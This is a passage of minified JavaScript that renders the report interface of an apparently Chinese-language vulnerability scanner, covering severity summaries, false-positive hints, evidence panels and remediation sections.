0:i.severity)||"info").toLowerCase();r.counts[Object.prototype.hasOwnProperty.call(r.counts,a)?a:"info"]+=1}),Array.from(t.values()).sort((i,s)=>{const r=["critical","high","medium","low","info"].find(n=>(i.counts[n]||0)>0)||"info",a=["critical","high","medium","low","info"].find(n=>(s.counts[n]||0)>0)||"info",o=(ni[r]??99)-(ni[a]??99);return o!==0?o:s.items.length!==i.items.length?s.items.length-i.items.length:(fn[i.label]??99)-(fn[s.label]??99)})}function Ys(e){const t=Qn(e);if(t.length===0)return"";const i=t.slice(0,4).map(s=>{const r=s.counts,a=["critical","high","medium","low","info"].find(n=>(r[n]||0)>0)||"info";return`
      <div class="${a==="critical"||a==="high"?"surface-card critical":a==="medium"?"surface-card medium":"surface-card low"}">
        <div class="surface-card-head">
          <span class="surface-card-title">${k(s.label)}</span>
          <span class="surface-card-badge">${k(a)}</span>
        </div>
        <div class="surface-card-count">${s.items.length}</div>
        <div class="surface-card-detail">严重 ${r.critical} / 高危 ${r.high} / 中危 ${r.medium} / 低危 ${r.low} / 信息 ${r.info}</div>
      </div>
    `}).join("");return`
    <div class="src-surface-overview fade-in-up">
      <div class="src-surface-overview-head">
        <div>
          <div class="src-surface-overview-title">风险面总览</div>
          <div class="src-surface-overview-subtitle">建议先查看风险面分布，再进入问题明细与证据详情。</div>
        </div>
        <div class="src-surface-overview-pill">${t.length} 个风险面</div>
      </div>
      <div class="src-surface-grid">${i}</div>
    </div>
  `}function Qs(e,t){const i=Qn(e);if(i.length===0)return{managementSummary:"当前未发现需要升级处理的风险面，可作为本次版本的基线记录。",priorities:["继续保持现有安全基线，并在后续版本变更后复扫确认。","将当前结果与修复记录一并留档，便于后续验收比对。","对新增页面、接口和第三方资源保持持续监控。"]};const s=i.slice(0,3).map(l=>{const u=l.counts,g=["critical","high","medium","low","info"].find(c=>(u[c]||0)>0)||"info";return`${l.label}${l.items.length}项，最高${g}`}),r=t.fp_count||0,a="当前主要风险面集中在 "+s.join("；")+"。结果已按可信度和验证状态分层，可直接用于客户沟通与整改排期。",n=[(t.critical||0)+(t.high||0)>0?"先关闭严重和高危项，优先收口已经暴露到公网边界的入口与配置缺口。":"先处理中危项和集中风险面，避免问题在后续版本中继续扩散。","再对已验证项完成修复、回归和留档，确保这次整改可以复测、可以交付。",r>0?"最后安排建议复核项的人工确认，区分真实问题与防护页、软 404 等干扰信号。":"最后把本次结果沉淀为安全基线，作为后续版本对比和验收依据。"];return{managementSummary:a,priorities:n}}function er(e){e=e||{},!e.scan_id&&e.id&&(e.scan_id=e.id),Te=ia(e.findings||[]),Rt=0,vt="generic",ot=!1,Pe=e.scan_id||null,Zi=e.url||"",Kn=typeof e.score=="number"?e.score:parseInt(e.score,10)||0,Qt=e.summary||{critical:0,high:0,medium:0,low:0,info:0,total:0,fp_count:0};const t=typeof e.score=="number"?e.score:parseInt(e.score,10)||0,i=e.summary||{critical:0,high:0,medium:0,low:0,info:0,total:0},s=e.risk_level||"未知",r=e.url||"",a=document.getElementById("result-content")||document.getElementById("result-container");if(!a){setTimeout(()=>er(e),0);return}let o="";o+=na(t,s,i,r,e),e.quality&&e.quality.overall_score!==void 0&&(o+=ea(e.quality,e.dedup_stats)),o+=Ys(Te);const n=Te.length>0?Te[0]:null;o+='<div class="src-result-layout">',o+='<div class="src-result-sidebar">'+ra(Te,Rt)+"</div>",o+='<div class="src-result-detail" id="src-detail-panel">'+pi(n)+"</div>",o+="</div>",a.innerHTML=o,oa(),ta()}function ea(e,t){const i=e.overall_score||0,s=i>=80?"#73c990":i>=60?"#f0a732":"#c75450",r=e.coverage_score||0,a=e.reliability_score||0,o=e.depth_score||0,n=e.recommendations||[],l=e.coverage_breakdown||{},u=e.reliability_breakdown||{},g=l.types_detected||[],c=t||{},p=c.original_count!==void 0?`<div class="src-quality-dedup">
         <span class="src-quality-label">去重统计</span>
         <span class="src-quality-stat">原始 ${c.original_count||0}</span>
         <span class="src-quality-arrow">→</span>
         <span class="src-quality-stat highlight">${c.deduplicated_count||0}</span>
         ${c.duplicate_count>0?`<span class="src-quality-tag">移除重复 ${c.duplicate_count}</span>`:""}
         ${c.correlation_groups>0?`<span class="src-quality-tag">关联组 ${c.correlation_groups}</span>`:""}
       </div>`:"",v=u.fp_rate!==void 0?(u.fp_rate*100).toFixed(0)+"%":"-",b=u.high_confidence_rate!==void 0?(u.high_confidence_rate*100).toFixed(0)+"%":"-";return`
    <div class="src-quality-panel" id="src-quality-panel">
      <div class="src-quality-header" id="src-quality-toggle">
        <div class="src-quality-score-wrap">
          <div class="src-quality-ring" style="border-color:${s}">
            <span style="color:${s};font-size:22px;font-weight:700">${i}</span>
          </div>
          <span class="src-quality-title">扫描可信度</span>
        </div>
        <div class="src-quality-bars">
          ${r||a||o?`<div class="src-quality-bar-row">
            <span class="src-quality-bar-label">覆盖度</span>
            <div class="src-quality-bar"><div class="src-quality-bar-fill" style="width:${r}%;background:${r>=80?"#73c990":r>=60?"#f0a732":"#c75450"}"></div></div>
            <span class="src-quality-bar-val">${r}</span>
          </div>
          <div class="src-quality-bar-row">
            <span class="src-quality-bar-label">可靠性</span>
            <div class="src-quality-bar"><div class="src-quality-bar-fill" style="width:${a}%;background:${a>=80?"#73c990":a>=60?"#f0a732":"#c75450"}"></div></div>
            <span class="src-quality-bar-val">${a}</span>
          </div>
          <div class="src-quality-bar-row">
            <span class="src-quality-bar-label">深度</span>
            <div class="src-quality-bar"><div class="src-quality-bar-fill" style="width:${o}%;background:${o>=80?"#73c990":o>=60?"#f0a732":"#c75450"}"></div></div>
            <span class="src-quality-bar-val">${o}</span>
          </div>`:'<span class="src-quality-note">本次扫描未返回细分指标，只给总分</span>'}
        </div>
        <button class="src-quality-expand" id="src-quality-expand-btn">展开</button>
      </div>
      <div class="src-quality-detail" id="src-quality-detail" style="display:none">
        <div class="src-quality-grid">
          <div class="src-quality-section">
            <div class="src-quality-section-title">覆盖说明</div>
            <div class="src-quality-section-body">
              <div class="src-quality-kv"><span>检测漏洞类型</span><code>${g.length} 种</code></div>
              <div class="src-quality-kv"><span>类型列表</span><code>${k(g.join(", ")||"-")}</code></div>
              <div class="src-quality-kv"><span>总发现数</span><code>${l.total_findings||0}</code></div>
            </div>
          </div>
          <div class="src-quality-section">
            <div class="src-quality-section-title">可信度与复核</div>
            <div class="src-quality-section-body">
              <div class="src-quality-kv"><span>误报率</span><code>${v}</code></div>
              <div class="src-quality-kv"><span>高置信度比例</span><code>${b}</code></div>
              <div class="src-quality-kv"><span>建议复核数</span><code>${u.fp_count||0}</code></div>
              <div class="src-quality-kv"><span>高置信度数</span><code>${u.high_confidence_count||0}</code></div>
              <div class="src-quality-kv"><span>确认数</span><code>${l.confirmed_count||0}</code></div>
            </div>
          </div>
        </div>
        ${p}
        ${n.length>0?`
          <div class="src-quality-recommendations">
            <div class="src-quality-section-title">建议</div>
            <ul class="src-quality-rec-list">
              ${n.map(h=>`<li>${k(h)}</li>`).join("")}
            </ul>
          </div>
        `:""}
      </div>
    </div>
  `}function ta(){const e=document.getElementById("src-quality-toggle"),t=document.getElementById("src-quality-detail"),i=document.getElementById("src-quality-expand-btn");!e||!t||!i||(e.addEventListener("click",function(s){if(s.target===i)return;const r=t.style.display!=="none";t.style.display=r?"none":"block",i.textContent=r?"查看明细":"收起"}),i.addEventListener("click",function(s){s.stopPropagation();const r=t.style.display!=="none";t.style.display=r?"none":"block",i.textContent=r?"查看明细":"收起明细"}))}function ia(e){return e.slice().sort((t,i)=>{const s=gn(t.verification_status),r=gn(i.verification_status);if(s!==r)return s-r;const a=t.is_likely_fp?1:0,o=i.is_likely_fp?1:0;if(a!==o)return a-o;const n=ni[(t.severity||"").toLowerCase()]??99,l=ni[(i.severity||"").toLowerCase()]??99;return n!==l?n-l:(i.severity_score||0)-(t.severity_score||0)})}function gn(e){const t=String(e||"").toLowerCase();return t==="confirmed"?0:t==="probable"?1:t==="suspected"?2:3}function tr(e){const t=(e||[]).join(" ").toLowerCase(),i=[];return/cloudflare|akamai|incapsula|sucuri|cdn|waf|challenge|verify you are human|security check|bot detection/.test(t)&&i.push("CDN / WAF / 挑战页"),/login|log in|sign in|authentication|认证墙|password|csrf token/.test(t)&&i.push("登录墙 / 认证页"),/soft 404|page not found|not found|does not exist|模板错误页|通用错误页|404/.test(t)&&i.push("软 404 / 模板错误页"),i.length===0&&e&&e.length>0&&i.push("建议复核"),i}function na(e,t,i,s,r){const a=Yt(e);bt(e);const o=Mn(t),n=r.duration_ms?`<span class="meta-item">耗时 ${r.duration_ms}ms</span>`:"",l=r.scan_id?`<span class="meta-item">扫描 #${r.scan_id}</span>`:"",u=r.report_share_id?`<span class="meta-item">报告 ${k(r.report_share_id)}</span>`:"",g=r.scan_id&&le()?'<button class="src-export-btn" id="src-export-markdown" title="导出 SRC 格式 Markdown 报告">导出 SRC 报告</button>':"",p=(r.quality||{}).overall_score||0,v=p>0?`<span class="meta-item" style="color:${p>=80?"#73c990":p>=60?"#f0a732":"#c75450"}">质量 ${p}分</span>`:"",b=r.verification_stats||{},h=b.enabled?`<span class="meta-item verification-badge">
        <span class="v-confirmed" title="已验证">${b.confirmed||0}</span>
        <span class="v-probable" title="已验证/可信">${b.probable||0}</span>
        <span class="v-suspected" title="待人工复核">${b.suspected||0}</span>
       </span>`:"",m=i.total||0,y=i.fp_count||0,x=Math.max(0,m-y),w=i.critical||0,I=i.high||0,C=i.medium||0,P=i.low||0,M=i.info||0,D=w+I>0?"优先关闭已确认高危暴露面，再安排复测确认修复是否生效。":C>0?"先处理中危项，再复扫验证修复是否生效。":"当前结果偏健康，可作为客户基线留存并持续监控。",F="本次检测共输出 "+m+" 项结果，其中 "+x+" 项建议优先处置，"+y+" 项建议复核。",W="本报告适用于授权范围内的客户交付、复测留档与整改跟踪，已优先突出高风险、已验证项与待复核项，便于直接进入处置流程。",ee=r.scan_id?'<div class="src-report-action-hint src-report-action-hint-alert">建议优先处置已验证项，再安排人工复核建议复核项。</div>':"",E=Qs(Te,i),H=E.priorities.map((A,J)=>`<div class="src-report-priority-item"><span class="src-report-priority-index">${J+1}</span><span>${k(A)}</span></div>`).join(""),d=`
        <div class="result-clean">
          <div class="result-clean-title">本次未发现可确认的风险项</div>
          <div class="result-clean-text">已完成的检测项都没有取得可利用的证据，评分 ${e}（${k(t)}）。这不代表绝对安全，常见原因是目标有登录墙、WAF/CDN 拦截或扫描深度不够。</div>
          <ul class="result-clean-list">
            <li>换用「深度扫描」再跑一次，覆盖更多路径与参数</li>
            <li>把这份结果留作基线，之后每次复测对比评分变化</li>
            <li>如需对外交付，可导出报告作为本次体检记录</li>
          </ul>
        </div>`;return`
    <div class="src-report-header fade-in-up">
      <div class="src-score-wrap">
        <div class="src-score-ring" style="background:${a};color:#fff">
          <div class="src-score-value">${e}</div>
          <div class="src-score-label">安全评分</div>
        </div>
      </div>
      <div class="src-report-meta">
        <div class="src-report-title-row">
          <span class="risk-badge ${o}">${k(t)}</span>
          <span class="src-report-url">${k(s)}</span>
        </div>
        <div class="src-report-stats">
          <div class="src-stat critical"><div class="num">${w}</div><div class="label">严重</div></div>
          <div class="src-stat high"><div class="num">${I}</div><div class="label">高危</div></div>
          <div class="src-stat medium"><div class="num">${C}</div><div class="label">中危</div></div>
          <div class="src-stat low"><div class="num">${P}</div><div class="label">低危</div></div>
          <div class="src-stat info"><div class="num">${M}</div><div class="label">信息</div></div>
          <div class="src-stat total"><div class="num">${m}</div><div class="label">总计</div></div>
          <div class="src-stat" style="background:rgba(115,201,144,0.08)"><div class="num" style="color:#73c990">${x}</div><div class="label">待处理</div></div>
        </div>
        <div class="src-report-submeta">
          ${l}${n}${u}${v}${h}
          <span class="meta-item">发现于 ${li(r.discovered_at||new Date().toISOString())}</span>
        </div>
        <div class="src-report-actions">
          ${g}
          <button class="src-export-btn" id="src-copy-summary" title="复制当前报告摘要">复制摘要</button>
        </div>
        ${m===0?d:`<div class="src-report-summary">${k(F)}</div>
        <div class="src-report-intro">${k(W)}</div>
        <div class="src-report-exec-summary">
          <div class="src-report-exec-title">执行摘要</div>
          <div class="src-report-exec-text">结果已按风险等级、验证状态、证据完整度和可信度分层整理，建议复核项已单独标出，适合直接用于客户沟通、整改排期与验收留档。</div>
        </div>
        <div class="src-report-capability">
          <div class="src-report-capability-title">管理层关注</div>
          <div class="src-report-capability-text">${k(E.managementSummary)}</div>
        </div>
        <div class="src-report-capability">
          <div class="src-report-capability-title">检测摘要</div>
          <div class="src-report-capability-grid">
            <div class="src-report-capability-item"><span>已验证</span><strong>${b.confirmed||0}</strong></div>
            <div class="src-report-capability-item"><span>建议复核</span><strong>${y}</strong></div>
            <div class="src-report-capability-item"><span>当前重点</span><strong>控制误报 / 保证可交付</strong></div>
          </div>
          <div class="src-report-capability-text">当前更适合做基础安全检测、证据展示、复测验证和整改跟踪；遇到登录墙、WAF/CDN、软 404 等场景会自动降权提示，优先保证结果可信与可交付。</div>
        </div>
        <div class="src-report-next-step">
          <div class="src-report-next-step-title">修复优先级路线</div>
          <div class="src-report-next-step-text">${k(D)}${y>0?" 当前已识别 "+y+" 项建议复核结果，默认优先显示可信项，便于快速进入处置流程。":""}</div>
          <div class="src-report-priority-list">${H}</div>
          <div style="display:flex;gap:8px;flex-wrap:wrap;margin-top:10px">
            <button class="src-filter-btn" onclick="navigateTo('tickets')">工单</button>
            <button class="src-filter-btn" onclick="navigateTo('fixer')">修复</button>
          </div>
          ${ee}
        </div>`}
      </div>
    </div>
  `}function ra(e,t){let i=ot?e.filter(a=>!a.is_likely_fp):e,s=e.length-i.length,r='<div class="src-list-header">结果列表 <span class="src-list-count">'+i.length+"</span>";return r+='<button class="src-filter-btn" data-action="toggle-fp-filter" title="切换建议复核项显示">'+(ot?"显示全部":"优先可信项")+"</button>",s>0&&(r+='<span class="src-filter-note">已隐藏 '+s+" 项</span>"),r+="</div>",r+='<div class="src-list-items">',e.length===0?r+='<div class="src-empty">'+(ot?"筛选下没有结果":"本次扫描未发现可确认的风险项")+"</div>":i.forEach((a,o)=>{const n=(a.severity||"info").toLowerCase(),l=Xn[n]||"info",u=o===t?"active":"",g=a.parameter?`<code class="src-list-param">${k(a.parameter)}</code>`:"",c=String(a.type||"").toLowerCase(),p=Jn[c]||(a.type?String(a.type).toUpperCase():""),v=p?`<span class="src-list-type">${k(p)}</span>`:"",b=`<span class="src-list-surface">${k(Yn(a))}</span>`,h=a.url?new URL(a.url,window.location.href).hostname:"",m=a.url?new URL(a.url,window.location.href).pathname:"",y=tr(Array.isArray(a.fp_reasons)?a.fp_reasons:[]),x=y.length>0?y[0]:"待人工复核",w=a.is_likely_fp?`<span class="src-list-fp-tag src-list-fp-tag-alert" title="建议复核">${k(x)}</span>`:"",I=a.correlation_group?`<span class="src-list-corr" title="关联组 ${_e(a.correlation_group)}（${a.correlation_size||0} 个相关）">${k(a.correlation_group)}</span>`:"",C=a.merged_count>1?`<span class="src-list-merged" title="合并了 ${a.merged_count} 个重复项">×${a.merged_count}</span>`:"",P=a.finding_status||a.verification_status,M=a.status_label||{confirmed:"已确认",excluded:"已排除",suspected:"疑似",unverified:"未验证",probable:"疑似"}[P]||"未验证",D=P?`<span class="src-list-v ${k(P)}" title="${_e(M)}">${k(M)}</span>`:"",F=a.user_feedback?a.user_feedback.is_false_positive?'<span class="src-list-fb fp" title="已标记误报">误报</span>':'<span class="src-list-fb confirmed" title="已确认">确认</span>':"",W=String(a.adjusted_confidence||a.confidence||"medium"),ee=W==="high"?"高可信":W==="medium"?"中可信":W==="low"?"低可信":W;r+=`
        <div class="src-list-item ${u} ${l}" data-index="${o}">
          <div class="src-list-row top">
            <span class="src-sev-badge ${l}">${Gn[n]}</span>
            <span class="src-list-title" title="${_e(a.title||"")}">${k(a.title||"未命名漏洞")}</span>
            ${D}${F}${w}${C}
          </div>
          <div class="src-list-row meta">
            ${v}
            ${b}
            ${g}
            <span class="src-list-host" title="${_e(a.url||"")}">${k(h)}${k(m)}</span>
            <span class="src-list-confidence ${k(W)}">${k(ee)}</span>
            ${I}
          </div>
        </div>
      `}),r+="</div>",r}function pi(e,t){if(!e)return Te.length===0?'<div class="src-empty-detail">本次扫描没有可处置的风险项。<br><span style="font-size:12px">想覆盖更多入口可以换「深度扫描」再跑一次，或把这份结果作为基线留档。</span></div>':'<div class="src-empty-detail">从左侧选择一项查看证据和建议</div>';const i=(e.severity||"info").toLowerCase(),s=Xn[i]||"info",r=Gn[i]||"信息",a=e.evidence||{},o=e.location_detail||{},n={open:"待处理",confirmed:"已确认",false_positive:"误报",fixed:"已修复",unverified:"未验证",suspected:"疑似",excluded:"已排除"},l=e.finding_status||e.status||"unverified",u=Array.isArray(e.fp_reasons)?e.fp_reasons:[],g=tr(u),c=e.is_likely_fp?`<div class="src-fp-banner">
        <div class="src-fp-banner-title">疑似防护页 / 误报，建议优先复核</div>
        <div class="src-fp-banner-desc">${k(g.length>0?g.join(" · "):"页面更像 CDN/WAF 拦截、登录墙、软 404 或挑战页，而不是可直接利用的漏洞。")}</div>
      </div>`:"";let p='<div class="src-detail-card fade-in-up">';if(p+=`<div class="src-detail-header">
    <div class="src-detail-title-row">
      <span class="src-detail-severity ${s}">${r}</span>
      <h2 class="src-detail-title">${k(e.title||"未命名漏洞")}</h2>
      <span class="src-detail-status ${l}">${n[l]||l}</span>
    </div>
    <div class="src-detail-subtitle">
      <code class="src-detail-id">${k(e.id||"")}</code>
      <span class="src-detail-type">${k(Jn[String(e.type||"").toLowerCase()]||String(e.type||"").toUpperCase())}</span>
      ${e.cwe_id?`<span class="src-detail-cwe" title="Common Weakness Enumeration">${k(e.cwe_id)}</span>`:""}
      ${e.owasp_category?`<span class="src-detail-owasp">${k(e.owasp_category)}</span>`:""}
      ${e.cvss_score?`<span class="src-detail-cvss" title="${k(e.cvss_vector||"")}">CVSS ${e.cvss_score}</span>`:""}
      ${e.severity_score?`<span class="src-detail-score">评分 ${e.severity_score}/10</span>`:""}
      <span class="src-detail-confidence">置信度 ${k((e.adjusted_confidence||e.confidence||"medium").toString())}</span>
      ${e.verification_status?`<span class="src-detail-verify-badge ${e.verification_status}">${e.verification_status==="confirmed"?"已验证":e.verification_status==="probable"?"可复现":"待人工复核"}</span>`:""}
      ${e.is_likely_fp?'<span class="src-detail-fp-badge src-detail-fp-badge-alert">疑似防护页</span>':""}
      ${e.user_feedback?e.user_feedback.is_false_positive?'<span class="src-detail-fp-badge" title="您误报">已标记误报</span>':'<span class="src-detail-verify-badge verified" title="您已确认">客户确认</span>':""}
    </div>
    ${c}
  </div>`,p+=`<div class="src-detail-tabs">
    <button class="src-detail-tab active" data-tab="overview">概览</button>
    <button class="src-detail-tab" data-tab="evidence">请求 / 响应</button>
    <button class="src-detail-tab" data-tab="fix">修复</button>
  </div>`,p+='<div class="src-detail-panel active" data-panel="overview">',e.fp_score!==void 0||e.verification_score!==void 0||e.fp_reasons&&e.fp_reasons.length>0){if(p+=`<div class="src-detail-section">
      <div class="src-section-title">可信度与证据等级</div>
      <div class="src-section-body">`,e.fp_score!==void 0){const I=(e.fp_score*100).toFixed(0),C=e.fp_score>=.5?"#c75450":e.fp_score>=.3?"#f0a732":"#73c990";p+=`<div class="src-kv"><span class="src-k">误报概率</span><span class="src-v" style="color:${C}">${I}%</span></div>`}if(e.verification_score!==void 0){const I=e.verification_score>=80?"#73c990":e.verification_score>=60?"#f0a732":"#c75450";p+=`<div class="src-kv"><span class="src-k">验证得分</span><span class="src-v" style="color:${I}">${e.verification_score}/100</span></div>`}const x=e.verification_metadata||{},w=Array.isArray(x.techniques)?x.techniques:[];if(w.length>0){let I='<div style="margin-top:4px">';w.forEach(C=>{const P=!!(C&&C.passed),M=C&&(C.note||C.detail)||"";I+=`<div style="font-size:12px;color:var(--text-secondary);line-height:1.9"><span style="color:${P?"#73c990":"#c75450"};font-weight:700;margin-right:4px">${P?"✓":"✗"}</span>${k(C&&C.name||"未命名技术")}${M?` <span style="color:var(--text-tertiary)">— ${k(M)}</span>`:""}</div>`}),I+="</div>",p+=`<div class="src-kv"><span class="src-k">验证证据链</span><span class="src-v">${I}</span></div>`}else e.verification_techniques&&e.verification_techniques.length>0&&(p+=`<div class="src-kv"><span class="src-k">验证技术</span><span class="src-v">${k(e.verification_techniques.join(", "))}</span></div>`);x.summary&&(p+=`<div class="src-kv"><span class="src-k">验证结论</span><span class="src-v" style="color:var(--text-primary)">${k(x.summary)}</span></div>`),e.fp_reasons&&e.fp_reasons.length>0&&(p+=`<div class="src-fp-reasons"><ul>${e.fp_reasons.map(I=>`<li>${k(I)}</li>`).join("")}</ul></div>`),p+="</div></div>"}p+=`<div class="src-detail-section">
    <div class="src-section-title">漏洞描述</div>
    <div class="src-section-body">${k(e.description||"暂无描述")}</div>
  </div>`,p+=`<div class="src-detail-section">
    <div class="src-section-title">实际影响</div>
    <div class="src-section-body">${k(e.impact||"暂无影响说明")}</div>
  </div>`,p+=`<div class="src-detail-section">
    <div class="src-section-title">精准位置</div>
    <div class="src-section-body">
      <div class="src-kv"><span class="src-k">URL</span><code class="src-v">${k(o.url||e.url||"")}</code></div>
      ${o.method?`<div class="src-kv"><span class="src-k">方法</span><code class="src-v">${k(o.method)}</code></div>`:""}
      ${o.parameter||e.parameter?`<div class="src-kv"><span class="src-k">参数</span><code class="src-v">${k(o.parameter||e.parameter)}</code></div>`:""}
      ${o.parameter_type?`<div class="src-kv"><span class="src-k">参数类型</span><code class="src-v">${k(o.parameter_type)}</code></div>`:""}
      ${o.code_location?`<div class="src-kv"><span class="src-k">代码位置</span><code class="src-v">${k(o.code_location)}</code></div>`:""}
      ${o.snippet?`<div class="src-kv"><span class="src-k">上下文</span><span class="src-v">${k(o.snippet)}</span></div>`:""}
      ${!o.url&&e.location?`<div class="src-kv"><span class="src-k">位置</span><span class="src-v">${k(e.location)}</span></div>`:""}
    </div>
  </div>`,Array.isArray(e.reproduce_steps)&&e.reproduce_steps.length>0&&(p+=`<div class="src-detail-section">
      <div class="src-section-title">复测步骤</div>
      <ol class="src-repro-steps">`,e.reproduce_steps.forEach(x=>{p+=`<li>${k(x)}</li>`}),p+="</ol></div>"),p+="</div>",p+='<div class="src-detail-panel" data-panel="evidence">',p+=sa(a,e),p+="</div>",p+='<div class="src-detail-panel" data-panel="fix">';const v=e.fix_suggestion||"暂无建议",b=v.split(/\n+/).map(x=>x.trim()).filter(Boolean),h=b[0]||"暂无建议",m=b.slice(1,4);p+=`<div class="src-detail-section">
    <div class="src-section-title">修复结论</div>
    <div class="src-section-body">
      <div style="font-weight:700;margin-bottom:6px;color:var(--text-primary)">${k(h)}</div>
      <div style="font-size:12px;color:var(--text-secondary);line-height:1.7">${k(v)}</div>
    </div>
  </div>`,m.length>0&&(p+=`<div class="src-detail-section">
      <div class="src-section-title">实施步骤</div>
      <div class="src-section-body"><ol style="margin:0;padding-left:18px;line-height:1.8;color:var(--text-secondary)">`,m.forEach(x=>{p+=`<li>${k(x)}</li>`}),p+="</ol></div></div>"),p+=`<div class="src-detail-section">
    <div class="src-section-title">修复完成后的检查</div>
    <div class="src-section-body"><ul style="margin:0;padding-left:18px;line-height:1.8;color:var(--text-secondary)">
      <li>重新扫描同一地址，确认对应漏洞已消失。</li>
      <li>核对安全头、Cookie、重定向或页面响应是否符合预期。</li>
      <li>如果为高危项，建议先在测试环境验证再发布到生产。</li>
    </ul></div>
  </div>`,p+=aa(e.fix_code||{}),p+="</div>",Array.isArray(e.references)&&e.references.length>0&&(p+=`<div class="src-detail-section">
      <div class="src-section-title">参考资料</div>
      <ul class="src-references">`,e.references.forEach(x=>{p+=`<li><a href="${_e(x)}" target="_blank" rel="noopener">${k(x)}</a></li>`}),p+="</ul></div>"),Pe&&le()&&(p+=`<div class="src-detail-actions">
      <button class="src-action-btn verify" data-action="poc" data-finding-id="${_e(e.id||"")}" title="用多技术交叉验证确认该漏洞是否真实可利用，并给出证据链">🔬 PoC 验证</button>
      <button class="src-action-btn verify" data-action="verify" data-finding-id="${_e(e.id||"")}" title="重新请求目标并尝试验证是否仍可复现">复测验证</button>
      <button class="src-action-btn false-positive" data-action="fp" data-finding-id="${_e(e.id||"")}" title="如果你判断该项不是实际漏洞，可标记为误报或观察项">标记复核</button>
      <button class="src-action-btn confirm" data-action="confirm" data-finding-id="${_e(e.id||"")}" title="如果你确认该项真实存在，可标记为有效漏洞并进入修复流程">确认有效</button>
      <button class="src-action-btn ticket" data-action="ticket" data-finding-id="${_e(e.id||"")}" title="将该漏洞转为修复工单并跟踪处理">转工单</button>
    </div>`);const y=li(e.discovered_at||"");return y&&y!=="-"&&(p+=`<div class="src-detail-footer">
      <span>发现时间：${y}</span>
    </div>`),p+="</div>",p}function sa(e,t){const i=!!e.request,s=!!e.response,r=!!e.payload,a=!!e.screenshot,o=!!e.notes,n=!!e.matched_signature,l=vn(e.request),u=vn(e.response);let g='<div class="src-detail-section">';(r||n||o)&&(g+=`<div class="src-section-title">命中信息</div>
    <div class="src-section-body src-evidence-meta">`,r&&(g+=`<div class="src-evidence-row">
        <span class="src-evidence-label">Payload</span>
        <code class="src-payload">${k(e.payload)}</code>
        <button class="src-copy-btn" data-copy="${_e(e.payload)}">复制</button>
      </div>`),n&&(g+=`<div class="src-evidence-row">
        <span class="src-evidence-label">命中签名</span>
        <code class="src-signature">${k(e.matched_signature)}</code>
      </div>`),o&&(g+=`<div class="src-evidence-row">
        <span class="src-evidence-label">备注</span>
        <span>${k(e.notes)}</span>
      </div>`),g+="</div>"),g+=`<div class="src-section-title">证据</div>
    <div class="src-section-body src-evidence-meta">`;const c=t.finding_status||t.verification_status||(t.is_likely_fp?"suspected":"unverified"),p=t.status_label||{confirmed:"已确认",excluded:"已排除",suspected:"疑似",unverified:"未验证",probable:"疑似"}[c]||"未验证",v=c==="confirmed"?"A级（已确认）":c==="suspected"?"B级（疑似）":c==="excluded"?"排除":"C级（未验证）",b=e.location||e.position||e.selector||e.header||e.parameter||e.path||e.url||"";return g+=`<div class="src-evidence-row"><span class="src-evidence-label">可信度</span><span>${k(p)}</span></div>`,g+=`<div class="src-evidence-row"><span class="src-evidence-label">证据等级</span><span>${k(v)}</span></div>`,b&&(g+=`<div class="src-evidence-row"><span class="src-evidence-label">命中位置</span><span>${k(b)}</span></div>`),g+=`<div class="src-evidence-row"><span class="src-evidence-label">误报概率</span><span>${t.fp_score!==void 0?(t.fp_score*100).toFixed(0)+"%":"—"}</span></div>`,l&&(g+=`<div class="src-evidence-row"><span class="src-evidence-label">请求摘要</span><span>${k(l)}</span></div>`),u&&(g+=`<div class="src-evidence-row"><span class="src-evidence-label">响应摘要</span><span>${k(u)}</span></div>`),g+="</div>",(i||s)&&(g+=`<div class="src-section-title">HTTP 流量</div>
    <div class="src-traffic-viewer">`,i&&(g+=`<div class="src-traffic-panel">
        <div class="src-traffic-header">
          <span>请求</span>
          <button class="src-copy-btn" data-copy="${_e(e.request)}">复制</button>
        </div>
        <pre><code>${k(e.request)}</code></pre>
      </div>`),s&&(g+=`<div class="src-traffic-panel">
        <div class="src-traffic-header">
          <span>响应</span>
          <button class="src-copy-btn" data-copy="${_e(e.response)}">复制</button>
        </div>
        <pre><code>${k(e.response)}</code></pre>
      </div>`),g+="</div>"),a&&(g+=`<div class="src-screenshot-row">
      <span class="src-evidence-label">截图</span>
      <img src="${_e(e.screenshot)}" alt="证据截图" loading="lazy">
    </div>`),!i&&!s&&!r&&!a&&!o&&!n&&(g+=`<div class="src-section-title">证据</div>
    <div class="src-section-body"><div class="src-no-evidence">无详细技术证据</div></div>`),g+="</div>",g}function vn(e){if(!e)return"";const t=String(e).split(/\r?\n/).map(n=>n.trim()).filter(Boolean);if(!t.length)return"";const i=t.find(n=>/^HTTP\/\d/i.test(n)),s=t.find(n=>/^(GET|POST|PUT|PATCH|DELETE|HEAD|OPTIONS)\s+/i.test(n)),r=s?s.split(/\s+/).slice(0,2).join(" "):"",a=t.filter(n=>/^[A-Za-z0-9\-]+:\s*/.test(n)).slice(0,3),o=[];return i&&o.push(i.replace(/^HTTP\/\d\.\d\s*/i,"HTTP ")),r&&o.push(r),a.length&&o.push(a.join(" | ")),o.join(" · ").slice(0,220)}function aa(e){const i=[{key:"nginx",label:"Nginx"},{key:"apache",label:"Apache"},{key:"express",label:"Express"},{key:"flask",label:"Flask"},{key:"spring_boot",label:"Spring Boot"},{key:"cloudflare",label:"Cloudflare"},{key:"generic",label:"通用"}].filter(r=>e[r.key]);if(i.length===0)return"";let s=`<div class="src-detail-section">
    <div class="src-section-title">修复代码</div>
    <div class="src-fix-tabs">`;return i.forEach(r=>{const a=r.key===vt?"active":"";s+=`<button class="src-fix-tab ${a}" data-tab="${r.key}">${r.label}</button>`}),s+="</div>",i.forEach(r=>{const a=r.key===vt?"active":"hidden";s+=`<div class="src-fix-panel ${a}" data-panel="${r.key}">
      <pre><code>${k(e[r.key])}</code></pre>
      <button class="src-copy-btn" data-copy="${_e(e[r.key])}">复制代码</button>
